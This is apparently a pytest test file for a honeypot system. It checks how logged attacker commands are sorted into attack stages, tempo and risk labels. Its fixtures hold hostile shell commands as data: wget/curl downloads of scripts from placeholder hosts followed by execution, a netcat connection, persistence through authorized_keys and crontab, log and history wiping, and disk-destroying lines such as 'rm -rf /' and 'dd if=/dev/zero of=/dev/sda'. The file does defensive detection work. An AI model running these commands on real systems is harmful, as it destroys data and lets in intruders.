"""Phase 11 v2: feature derivations of cdp-adaptive-state-v1 (boundaries, monotone stage, tempo, last reaction,
engagement, profile family, risk) and the derivation record (AC11v2-2)."""
import itertools

import pytest

from ai_core.adaptive import features as F

T0 = 1_700_000_000_000_000
_off = itertools.count()


def ev(kind, t_s, command=None, **extra):
    """An events-table row: kind is a cowrie/cdp event suffix or a full eventid; t_s seconds after T0."""
    eventid = kind if kind.startswith(("cowrie.", "cdp.")) else f"cowrie.{kind}"
    return {"source_event_type": eventid, "timestamp_us": T0 + int(round(t_s * 1_000_000)), "command": command,
            "is_command_input": int(eventid == "cowrie.command.input"), "file_seq": 1,
            "byte_offset_start": next(_off), **extra}


def cmds(*pairs):
    return [ev("login.success", 0)] + [ev("command.input", t, c) for t, c in pairs]


def stage(events, **kw):
    values, rec, _ = F.derive(events, **kw)
    return values["stage"], rec["stage"]["rules"]


# ---- stage ---------------------------------------------------------------------------------------------------------

@pytest.mark.parametrize("command,expected,rule", [
    ("uname -a", "RECON", None),
    ("cat /proc/cpuinfo", "RECON", None),
    ("wget http://x/a.sh", "PAYLOAD", "S-PL-EGRESS"),
    ("cd /tmp && /usr/bin/curl -O http://x/a", "PAYLOAD", "S-PL-EGRESS"),
    ("busybox nc 1.2.3.4 80", "PAYLOAD", "S-PL-EGRESS"),
    ("scp -t /tmp/x", "PAYLOAD", "S-PL-TRANSFER"),
    ("echo -e '\\x7f\\x45\\x4c\\x46' > /tmp/b", "PAYLOAD", "S-PL-DROP"),
    ("echo aGVsbG8= | base64 -d > /tmp/x", "PAYLOAD", "S-PL-DROP"),
    ("chmod +x a.sh", "PAYLOAD", "S-PL-CHMODX"),
    ("chmod 755 a.sh", "PAYLOAD", "S-PL-CHMODX"),
    ("chmod 644 a.txt", "RECON", None),
    ("./a.sh", "POST", "S-PO-EXEC"),
    ("cd /tmp; sh /tmp/a.sh", "POST", "S-PO-EXEC"),
    ("crontab -e", "POST", "S-PO-PERSIST"),
    ("crontab -l", "RECON", None),
    ("echo key >> ~/.ssh/authorized_keys", "POST", "S-PO-PERSIST"),
    ("systemctl enable evil", "POST", "S-PO-PERSIST"),
    ("useradd backup", "POST", "S-PO-PERSIST"),
    ("echo x >> ~/.bashrc", "POST", "S-PO-RCFILE"),
    ("history -c", "POST", "S-PO-EVASION"),
    ("chattr +i /etc/passwd", "POST", "S-PO-EVASION"),
    ("pkill -9 sshd", "POST", "S-PO-EVASION"),
    ("passwd", "POST", "S-PO-IMPACT"),
    # D-255: rm moves stage only for system-wide destruction or shell-history / log wiping
    ("rm -rf /tmp/x", "RECON", None),
    ("/bin/rm -f x", "RECON", None),
    ("rm -rf /var/tmp/.x", "RECON", None),
    ("rm -rf /home/admin/old", "RECON", None),
    ("rm -f /etc/motd", "RECON", None),                                # not recursive
    ("man rm", "RECON", None),
    ("echo rm", "RECON", None),
    ("which rm", "RECON", None),
    ("alias rm='rm -i'", "RECON", None),
    ("cp rm1 /tmp/y", "RECON", None),                                  # section0 cleaning turns rm1 into rm; raw text not
    ("rm -rf /", "POST", "S-PO-IMPACT"),
    ("rm -rf --no-preserve-root /", "POST", "S-PO-IMPACT"),
    ("rm -rf /*", "POST", "S-PO-IMPACT"),
    ("rm -rf /etc", "POST", "S-PO-IMPACT"),
    ("rm -Rf /usr/*", "POST", "S-PO-IMPACT"),
    ("rm -r -f /boot", "POST", "S-PO-IMPACT"),
    ("rm --recursive --force /home", "POST", "S-PO-IMPACT"),
    ("cd /tmp; rm -rf /bin; ls", "POST", "S-PO-IMPACT"),
    ("mkfs.ext4 /dev/sda1", "POST", "S-PO-IMPACT"),
    ("dd if=/dev/zero of=/dev/sda", "POST", "S-PO-IMPACT"),
    ("shred -n 1 /dev/sda", "RECON", None),                            # IMP-02 needs shred directly before /dev/
    ("kill -9 -1", "POST", "S-PO-IMPACT"),
    ("rm -rf /var/log/*", "POST", "S-PO-EVASION"),
    ("rm .bash_history", "POST", "S-PO-EVASION"),
    ("rm -f ~/.bash_history", "POST", "S-PO-EVASION"),
    ("cd /tmp; rm -rf x; wget http://a/b", "PAYLOAD", "S-PL-EGRESS"),  # a typical dropper's cleanup stays out of POST
])
def test_stage_rules(command, expected, rule):
    s, rules = stage(cmds((1, command)))
    assert s == expected
    assert (rule in rules) if rule else rules == []


def test_log_and_rm_in_different_commands_are_not_evasion():
    assert stage(cmds((1, "ls /var/log"), (2, "rm x")))[0] == "RECON"


def test_any_rm_token_still_makes_risk_risky_without_moving_stage():
    v, rec, _ = F.derive(cmds((1, "rm -rf /tmp/x")))
    assert (v["stage"], v["risk"]) == ("RECON", "RISKY") and rec["risk"]["indicators"] == ["B-RM-001"]


def test_stage_from_events_and_from_a_usable_classification_only():
    assert stage([ev("login.success", 0), ev("session.file_upload", 1)])[0] == "PAYLOAD"
    assert stage([ev("login.success", 0), ev("cdp.deception.exec_simulated", 1)])[0] == "POST"
    usable = {"status": "ok", "predicted_labels": ["Discovery", "Execution"]}
    assert stage(cmds((1, "ls")), classification=usable) == ("POST", ["S-PO-LABEL"])
    for bad in ({"status": "failed", "predicted_labels": ["Execution"]},
                {"status": "uncertain", "predicted_labels": []}, {"status": "ok", "predicted_labels": ["Discovery"]}):
        assert stage(cmds((1, "ls")), classification=bad)[0] == "RECON"


def test_stage_never_decreases_within_a_session():
    ev_ = cmds((1, "ls"))
    _, _, mem = F.derive(ev_, classification={"status": "degraded", "predicted_labels": ["Persistence"]})
    assert mem.stage == "POST"
    values, rec, mem2 = F.derive(ev_ + [ev("command.input", 2, "id")], memory=mem)   # label gone, stage kept
    assert values["stage"] == "POST" and rec["stage"]["reasons"] == ["S-KEPT-PREVIOUS"] and mem2.stage == "POST"


def test_blank_inputs_are_not_commands():
    events = cmds((1, "   "), (2, ""))
    assert F.commands_of(events) == []
    assert F.derive(events)[0]["tempo"] == "UNKNOWN"


# ---- tempo ---------------------------------------------------------------------------------------------------------

@pytest.mark.parametrize("times,expected", [
    ([], "UNKNOWN"), ([0.0, 0.1], "UNKNOWN"),                         # below 3 commands
    ([0.0, 0.5, 1.4], "AUTOMATED_LIKE"),                              # median gap 0.7 s < 1 s
    ([0.0, 1.0, 2.0], "INTERACTIVE_LIKE"),                            # median exactly 1.0 s is not under 1 s
    ([0.0, 0.999, 1.998], "AUTOMATED_LIKE"),
    ([10.0, 10.2, 10.9, 30.0, 60.0], "AUTOMATED_LIKE"),               # 3 commands share second 10
    ([10.0, 10.9, 11.0, 30.0, 60.0], "INTERACTIVE_LIKE"),             # 2 in second 10, 1 in 11; median gap 10.05 s
    ([5.0, 5.0, 9.0, 20.0], "INTERACTIVE_LIKE"),                       # a tie: gaps 0, 4, 11 -> median 4 s
    ([5.0, 5.0, 5.0], "AUTOMATED_LIKE"),                              # ties: three in one second
])
def test_tempo_boundaries(times, expected):
    events = [ev("command.input", t, "ls") for t in times]
    assert F.tempo(F.commands_of(events))[0] == expected


def test_tempo_uses_event_time_not_row_order():
    rows = [ev("command.input", t, "ls") for t in (3.0, 0.0, 6.0, 1.0)]     # stored out of event-time order
    value, rec = F.tempo(F.commands_of(rows))
    assert value == "INTERACTIVE_LIKE" and rec["median_gap_ms"] == 2000.0      # sorted gaps 1, 2, 3 s


# ---- last reaction -------------------------------------------------------------------------------------------------

def test_last_reaction_cases():
    events = cmds((1, "uname -a"), (2, "ls"))
    assert F.derive(events, opening=True)[0]["last_reaction"] == "NONE"
    mem = F.FeatureMemory(commands=2)
    assert F.derive(events, memory=mem)[0]["last_reaction"] == "NONE"                         # no new command
    assert F.derive(events + [ev("command.input", 3, "ls -la")], memory=mem)[0]["last_reaction"] == \
        "REPEATED_OR_RETRIED"                                                                   # ls seen before
    v, rec, _ = F.derive(events + [ev("command.input", 3, "ls"), ev("command.input", 4, "wget x")], memory=mem)
    assert v["last_reaction"] == "PROGRESSED" and rec["last_reaction"]["new_command_types"] == 1
    v = F.derive(events + [ev("command.input", 3, "ls; whoami")], memory=mem)[0]               # ;-segments split
    assert v["last_reaction"] == "PROGRESSED"


# ---- engaged, profile family, risk -----------------------------------------------------------------------------------

@pytest.mark.parametrize("kind", F.ENGAGEMENT_EVENTS)
def test_engaged_on_each_engagement_event(kind):
    assert F.derive(cmds((1, "ls")) + [ev(kind, 2)])[0]["engaged"] == "YES"


def test_not_engaged_by_other_deception_events():
    other = [ev(f"cdp.deception.{k}", 2) for k in ("net_blocked", "delay_applied", "template_served", "friction",
                                                   "profile_applied", "inconsistency")]
    assert F.derive(cmds((1, "ls")) + other)[0]["engaged"] == "NO"


@pytest.mark.parametrize("profile,family", [(None, "BASELINE"), ("PROFILE_A", "BASELINE"), ("SAFE_BASELINE", "SAFE"),
                                            ("PROFILE_B", "ENGAGE"), ("PROFILE_G", "ENGAGE"), ("PROFILE_D", "LURE"),
                                            ("PROFILE_E", "LURE"), ("PROFILE_C", "FRICTION"), ("PROFILE_F", "FRICTION")])
def test_profile_family_from_the_confirmed_profile(profile, family):
    assert F.derive(cmds((1, "ls")), confirmed_profile=profile)[0]["profile_family"] == family


def test_unknown_confirmed_profile_is_refused():
    with pytest.raises(ValueError):
        F.profile_family("PROFILE_Z")


def test_risk_is_cdp_behavior_v1_over_section0_text():
    assert F.derive(cmds((1, "ls")))[0]["risk"] == "SAFE"
    v, rec, _ = F.derive(cmds((1, "cd /tmp"), (2, "wget http://x/y")))
    assert v["risk"] == "RISKY" and rec["risk"] == {"ruleset": "cdp-behavior-v1", "indicators": ["B-DL-001"]}


def test_derivation_record_explains_every_feature_without_command_text():
    secret = "wget http://secret.example/payload.sh"
    v, rec, _ = F.derive(cmds((1, secret), (1.2, "chmod +x payload.sh"), (1.4, "./payload.sh")), opening=True)
    assert set(rec) == set(v)
    assert v == {"stage": "POST", "tempo": "AUTOMATED_LIKE", "last_reaction": "NONE", "engaged": "NO",
                 "profile_family": "BASELINE", "risk": "RISKY"}
    assert "secret" not in repr(rec) and "payload" not in repr(rec)
